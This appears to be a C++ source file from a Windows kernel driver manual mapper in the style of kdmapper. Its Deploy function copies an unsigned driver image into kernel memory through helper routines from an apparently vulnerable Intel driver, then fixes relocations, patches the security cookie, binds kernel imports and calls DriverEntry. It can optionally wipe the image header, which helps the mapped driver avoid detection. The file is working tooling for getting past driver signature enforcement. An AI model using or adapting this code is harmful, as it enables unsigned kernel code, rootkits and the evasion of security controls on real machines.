#include "kdmapper.hpp"
#include <Windows.h>
#include <iostream>

#include "utils.hpp"
#include "intel_driver.hpp"
#include "nt.hpp"
#include "portable_executable.hpp"

void ApplyRelocs(pe::vec_relocs relocs, const ULONG64 delta) {
    for (const auto& r : relocs) {
        for (auto i = 0u; i < r.count; ++i) {
            const uint16_t type = r.item[i] >> 12;
            const uint16_t off  = r.item[i] & 0xFFF;
            if (type == IMAGE_REL_BASED_DIR64)
                *reinterpret_cast<ULONG64*>(r.address + off) += delta;
        }
    }
}

bool PatchCookie(void* local_img, ULONG64 k_base) {
    auto hdrs = pe::NtHdrs(local_img);
    if (!hdrs)
        return false;

    auto lc_rva = hdrs->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG].VirtualAddress;
    if (!lc_rva) {
        vLog(L"[+] No load config dir, cookie skip" << std::endl);
        return true;
    }

    auto lc = (PIMAGE_LOAD_CONFIG_DIRECTORY)((uintptr_t)local_img + lc_rva);
    auto cookie = lc->SecurityCookie;
    if (!cookie) {
        vLog(L"[+] No security cookie, skip" << std::endl);
        return true;
    }

    cookie = cookie - (uintptr_t)k_base + (uintptr_t)local_img;

    if (*(uintptr_t*)(cookie) != 0x2B992DDFA232) {
        vLog(L"[-] Cookie already patched" << std::endl);
        return false;
    }

    vLog(L"[+] Patching security cookie" << std::endl);

    auto nc = 0x2B992DDFA232 ^ GetCurrentProcessId() ^ GetCurrentThreadId();
    if (nc == 0x2B992DDFA232)
        nc = 0x2B992DDFA233;

    *(uintptr_t*)(cookie) = nc;
    return true;
}

bool BindImports(pe::vec_imports imports) {
    for (const auto& mod : imports) {
        ULONG64 base = vutil::KModAddr(mod.module_name);
        if (!base) {
#if !defined(DISABLE_OUTPUT)
            std::cout << "[-] Missing dep: " << mod.module_name << std::endl;
#endif
            return false;
        }

        for (auto& fn : mod.fns) {
            ULONG64 addr = hdrv::KExport(base, fn.name);
            if (!addr) {
                if (base != hdrv::ntkAddr) {
                    addr = hdrv::KExport(hdrv::ntkAddr, fn.name);
                    if (!addr) {
#if !defined(DISABLE_OUTPUT)
                        std::cout << "[-] Unresolved: " << fn.name << " (" << mod.module_name << ")" << std::endl;
#endif
                        return false;
                    }
                }
            }
            *fn.address = addr;
        }
    }
    return true;
}

ULONG64 drvm::Deploy(BYTE* data, ULONG64 p1, ULONG64 p2, bool free, bool destroyHdr,
                     AllocMode mode, bool passAllocPtr, DeployCallback cb, NTSTATUS* code) {

    const PIMAGE_NT_HEADERS64 nt = pe::NtHdrs(data);
    if (!nt) {
        vLog(L"[-] Invalid PE" << std::endl);
        return 0;
    }

    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        vLog(L"[-] Not 64-bit image" << std::endl);
        return 0;
    }

    ULONG32 img_sz = nt->OptionalHeader.SizeOfImage;

    void* local_base = VirtualAlloc(nullptr, img_sz, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (!local_base)
        return 0;

    DWORD hdr_sz = (IMAGE_FIRST_SECTION(nt))->VirtualAddress;
    img_sz = img_sz - (destroyHdr ? hdr_sz : 0);

    ULONG64 k_base = 0;
    if (mode == AllocMode::Pages)
        k_base = hdrv::MmAllocIndepPagesEx(img_sz);
    else
        k_base = hdrv::KAlloc(nt::POOL_TYPE::NonPagedPool, img_sz);

    if (!k_base) {
        vLog(L"[-] Kernel alloc failed" << std::endl);
        VirtualFree(local_base, 0, MEM_RELEASE);
        return 0;
    }

    do {
        vLog(L"[+] Kernel base: 0x" << reinterpret_cast<void*>(k_base) << std::endl);

        memcpy(local_base, data, nt->OptionalHeader.SizeOfHeaders);

        const PIMAGE_SECTION_HEADER secs = IMAGE_FIRST_SECTION(nt);
        for (auto i = 0; i < nt->FileHeader.NumberOfSections; ++i) {
            if ((secs[i].Characteristics & IMAGE_SCN_CNT_UNINITIALIZED_DATA) > 0)
                continue;
            auto dst = reinterpret_cast<void*>(reinterpret_cast<ULONG64>(local_base) + secs[i].VirtualAddress);
            memcpy(dst, reinterpret_cast<void*>(reinterpret_cast<ULONG64>(data) + secs[i].PointerToRawData), secs[i].SizeOfRawData);
        }

        ULONG64 real_base = k_base;
        if (destroyHdr) {
            k_base -= hdr_sz;
            vLog(L"[+] Skipped 0x" << std::hex << hdr_sz << L" header bytes" << std::endl);
        }

        ApplyRelocs(pe::GetRelocs(local_base), k_base - nt->OptionalHeader.ImageBase);

        if (!PatchCookie(local_base, k_base)) {
            vLog(L"[-] Cookie patch failed" << std::endl);
            return 0;
        }

        if (!BindImports(pe::GetImports(local_base))) {
            vLog(L"[-] Import bind failed" << std::endl);
            k_base = real_base;
            break;
        }

        if (!hdrv::KWrite(real_base, (PVOID)((uintptr_t)local_base + (destroyHdr ? hdr_sz : 0)), img_sz)) {
            vLog(L"[-] Kernel write failed" << std::endl);
            k_base = real_base;
            break;
        }

        if (mode == AllocMode::Pages) {
            auto ProtStr = [](ULONG p) -> const char* {
                switch (p) {
                case PAGE_NOACCESS:          return "NOACCESS";
                case PAGE_READONLY:          return "READONLY";
                case PAGE_READWRITE:         return "READWRITE";
                case PAGE_EXECUTE:           return "EXECUTE";
                case PAGE_EXECUTE_READ:      return "EXECUTE_READ";
                case PAGE_EXECUTE_READWRITE: return "EXECUTE_READWRITE";
                default:                     return "UNKNOWN";
                }
            };

            for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
                auto sec = &IMAGE_FIRST_SECTION(nt)[i];
                uintptr_t sa = k_base + sec->VirtualAddress;
                uint32_t  ss = sec->Misc.VirtualSize;

                if (ss <= 0) {
                    vLog(L"[*] Empty section skip: " << (char*)sec->Name << std::endl);
                    continue;
                }

                ULONG prot = PAGE_READONLY;
                if (sec->Characteristics & IMAGE_SCN_MEM_EXECUTE)
                    prot = (sec->Characteristics & IMAGE_SCN_MEM_WRITE) ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ;
                else if (sec->Characteristics & IMAGE_SCN_MEM_WRITE)
                    prot = PAGE_READWRITE;
                else if (sec->Characteristics & IMAGE_SCN_MEM_READ)
                    prot = PAGE_READONLY;

                vLog(L"[+] Section " << (char*)sec->Name
                    << L" base=0x" << std::hex << sa
                    << L" size=0x" << ss
                    << L" prot=" << ProtStr(prot) << std::dec << std::endl);

                if (!hdrv::MmSetProt(sa, ss, prot))
                    vLog(L"[-] MmSetProt failed for " << (char*)sec->Name << std::endl);
            }
        }

        const ULONG64 entry = k_base + nt->OptionalHeader.AddressOfEntryPoint;
        vLog(L"[<] DriverEntry 0x" << reinterpret_cast<void*>(entry) << std::endl);

        if (cb) {
            if (!cb(&p1, &p2, real_base, img_sz)) {
                vLog(L"[-] Callback returned false" << std::endl);
                k_base = real_base;
                break;
            }
        }

        NTSTATUS st = 0;
        if (!hdrv::KCall(&st, entry, (passAllocPtr ? real_base : p1), p2)) {
            vLog(L"[-] DriverEntry call failed" << std::endl);
            k_base = real_base;
            break;
        }

        if (code)
            *code = st;

        vLog(L"[+] DriverEntry returned 0x" << std::hex << st << std::endl);

        if (free) {
            vLog(L"[+] Freeing" << std::endl);
            bool fs = (mode == AllocMode::Pages)
                ? hdrv::MmFreeIndepPages(real_base, img_sz)
                : hdrv::KFree(real_base);

            vLog(fs ? L"[+] Freed\n" : L"[-] Free failed\n");
        }

        VirtualFree(local_base, 0, MEM_RELEASE);
        return real_base;

    } while (false);

    VirtualFree(local_base, 0, MEM_RELEASE);

    vLog(L"[+] Freeing on error" << std::endl);
    bool fs = (mode == AllocMode::Pages)
        ? hdrv::MmFreeIndepPages(k_base, img_sz)
        : hdrv::KFree(k_base);

    vLog(fs ? L"[+] Freed\n" : L"[-] Free failed\n");
    return 0;
}
